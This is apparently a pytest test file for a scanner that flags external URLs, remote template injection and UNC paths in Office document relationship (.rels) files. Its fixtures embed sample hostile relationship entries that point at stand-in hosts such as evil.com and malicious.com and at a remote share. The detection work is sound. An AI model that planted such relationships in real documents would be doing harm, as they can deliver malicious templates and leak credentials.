"""Tests for relationship_scanner.py — external URL detection."""

import os
import zipfile
import tempfile

import pytest

from analyzer.relationship_scanner import RelationshipScanner, Finding


@pytest.fixture
def scanner():
    return RelationshipScanner()


@pytest.fixture
def temp_extracted():
    td = tempfile.mkdtemp()

    rels = b"""\
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
</Relationships>"""
    os.makedirs(os.path.join(td, "_rels"), exist_ok=True)
    with open(os.path.join(td, "_rels", "test.rels"), "wb") as f:
        f.write(rels)

    yield td


class TestRelationshipScanner:
    def test_scan_clean_returns_empty(self, scanner, temp_extracted):
        findings = scanner.scan(temp_extracted)
        assert findings == []

    def test_detects_external_http_url(self, scanner):
        td = tempfile.mkdtemp()
        rels = b"""\
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://test" Target="https://evil.com/payload"/>
</Relationships>"""
        os.makedirs(os.path.join(td, "_rels"), exist_ok=True)
        with open(os.path.join(td, "_rels", "test.rels"), "wb") as f:
            f.write(rels)

        findings = scanner.scan(td)
        assert len(findings) == 1
        assert findings[0].vector == "EXTERNAL_URL"
        assert findings[0].severity == "MEDIUM"
        assert "https://evil.com/payload" in findings[0].description

    def test_detects_template_injection(self, scanner):
        td = tempfile.mkdtemp()
        rels = b"""\
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId99" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://malicious.com/template.dotm"/>
</Relationships>"""
        os.makedirs(os.path.join(td, "_rels"), exist_ok=True)
        with open(os.path.join(td, "_rels", "test.rels"), "wb") as f:
            f.write(rels)

        findings = scanner.scan(td)
        assert len(findings) == 1
        assert findings[0].vector == "TEMPLATE_INJECTION"
        assert findings[0].severity == "CRITICAL"
        assert findings[0].score == 35

    def test_detects_unc_path(self, scanner):
        td = tempfile.mkdtemp()
        rels = b"""\
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId2" Type="http://test" Target="\\\\server\\share\\malicious.dotm"/>
</Relationships>"""
        os.makedirs(os.path.join(td, "_rels"), exist_ok=True)
        with open(os.path.join(td, "_rels", "test.rels"), "wb") as f:
            f.write(rels)

        findings = scanner.scan(td)
        assert len(findings) == 1
        assert findings[0].vector == "EXTERNAL_URL"
